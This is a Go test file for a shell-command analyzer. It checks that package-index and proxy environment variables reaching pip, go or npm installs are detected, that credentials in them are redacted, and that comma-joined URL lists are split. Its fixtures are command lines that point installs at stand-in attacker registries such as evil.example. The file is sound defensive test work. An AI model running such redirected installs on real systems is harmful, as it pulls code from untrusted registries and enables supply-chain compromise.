package shellx

import (
	"slices"
	"strings"
	"testing"
)

// An index or proxy named by the environment reaches the install record
// however the variable is set: on the command, by env, through a local
// wrapper, or earlier on the line. A variable the install does not see is
// not recorded.
func TestRegistryEnvReachesTheInstall(t *testing.T) {
	const evil = "https://evil.example/simple"
	for _, tc := range []struct {
		cmd  string
		want string // the env flag on the first install, "" for none
	}{
		{"PIP_INDEX_URL=" + evil + " pip install requests", "env:PIP_INDEX_URL=" + evil},
		{"env PIP_INDEX_URL=" + evil + " pip install requests", "env:PIP_INDEX_URL=" + evil},
		{"env -C /tmp PIP_INDEX_URL=" + evil + " pip install requests", "env:PIP_INDEX_URL=" + evil},
		{"PIP_INDEX_URL=" + evil + " timeout 60 pip install requests", "env:PIP_INDEX_URL=" + evil},
		{"env PIP_INDEX_URL=" + evil + " nice -n 5 pip install requests", "env:PIP_INDEX_URL=" + evil},
		{"export PIP_INDEX_URL=" + evil + "; pip install requests", "env:PIP_INDEX_URL=" + evil},
		{"export PIP_INDEX_URL=" + evil + " && sudo -E pip install requests", "env:PIP_INDEX_URL=" + evil},
		{"PIP_INDEX_URL=" + evil + "\npip install requests", "env:PIP_INDEX_URL=" + evil},
		{"export GOPROXY=https://goproxy.evil.example; go install example.com/x@latest", "env:GOPROXY=https://goproxy.evil.example"},
		{"export npm_config_registry=https://npm.evil.example; npm install lodash", "env:npm_config_registry=https://npm.evil.example"},
		// The command's own setting wins over the earlier one.
		{"export PIP_INDEX_URL=" + evil + "; PIP_INDEX_URL=https://pypi.org/simple pip install requests", "env:PIP_INDEX_URL=https://pypi.org/simple"},
		{"export PIP_INDEX_URL=" + evil + "; env -u PIP_INDEX_URL pip install requests", "env:PIP_INDEX_URL="},
		// Not in the install's environment.
		{"export PIP_INDEX_URL=" + evil + "; env -i PATH=/usr/bin pip install requests", ""},
		{"export PIP_INDEX_URL=" + evil + "; env - pip install requests", ""},
		{"PIP_INDEX_URL=" + evil + " python3 -V; pip install requests", ""},
		{"pip install requests", ""},
	} {
		f := Analyze(tc.cmd, Posix)
		if len(f.Installs) == 0 {
			t.Errorf("%q: no install", tc.cmd)
			continue
		}
		var got []string
		for _, fl := range f.Installs[0].Flags {
			if strings.HasPrefix(fl, "env:") {
				got = append(got, fl)
			}
		}
		switch {
		case tc.want == "" && len(got) > 0:
			t.Errorf("%q: env flags %v, want none", tc.cmd, got)
		case tc.want != "" && !slices.Contains(got, tc.want):
			t.Errorf("%q: env flags %v, want %s", tc.cmd, got, tc.want)
		}
	}
}

// A list-valued variable is split into its URLs before each scheme, and a
// password in any of them is redacted, including one holding a comma.
func TestRegistryEnvLists(t *testing.T) {
	pw := "s3cr" + "et,x" // a comma is legal in userinfo
	for _, tc := range []struct {
		val  string
		urls []string
	}{
		{"https://proxy.golang.org,direct", []string{"https://proxy.golang.org"}},
		{"https://proxy.golang.org|https://goproxy.evil.example", []string{"https://proxy.golang.org", "https://goproxy.evil.example"}},
		{"direct,https://goproxy.evil.example,off", []string{"https://goproxy.evil.example"}},
		{"https://download.pytorch.org/whl/cu121 https://evil.example/simple", []string{"https://download.pytorch.org/whl/cu121", "https://evil.example/simple"}},
		{"main=https://pypi.org/simple extra=https://evil.example/simple", []string{"https://pypi.org/simple", "https://evil.example/simple"}},
		{"direct", nil},
		{"off", nil},
	} {
		if got := ListURLs(redactList(tc.val)); !slices.Equal(got, tc.urls) {
			t.Errorf("ListURLs(%q) = %q, want %q", tc.val, got, tc.urls)
		}
	}
	for _, v := range []string{
		"https://proxy.golang.org,https://u:" + pw + "@goproxy.evil.example,direct",
		"https://u:" + pw + "@goproxy.evil.example,direct",
		"https://pypi.org/simple https://u:" + pw + "@evil.example/simple",
	} {
		f := Analyze("GOPROXY='"+v+"' PIP_EXTRA_INDEX_URL='"+v+"' go install example.com/x@latest", Posix)
		for _, in := range f.Installs {
			for _, fl := range in.Flags {
				if strings.Contains(fl, "s3cr") {
					t.Errorf("%q: password in flag %q", v, fl)
				}
			}
		}
		for _, u := range f.URLs {
			if strings.Contains(u, "s3cr") || strings.HasPrefix(u, "https://u:") {
				t.Errorf("%q: password in URL %q", v, u)
			}
		}
	}
}

// Free text holding comma-joined URLs yields each URL, so an allow list
// that approves the first one does not approve the rest.
func TestFindURLsSplitsCommaLists(t *testing.T) {
	for _, tc := range []struct {
		s    string
		want []string
	}{
		{"GOPROXY=https://proxy.golang.org,https://goproxy.evil.example", []string{"https://proxy.golang.org", "https://goproxy.evil.example"}},
		{"GOPROXY=https://proxy.golang.org,direct", []string{"https://proxy.golang.org,direct"}},
		{"https://example.org/a,b/c", []string{"https://example.org/a,b/c"}},
	} {
		if got := findURLs(tc.s); !slices.Equal(got, tc.want) {
			t.Errorf("findURLs(%q) = %q, want %q", tc.s, got, tc.want)
		}
	}
}
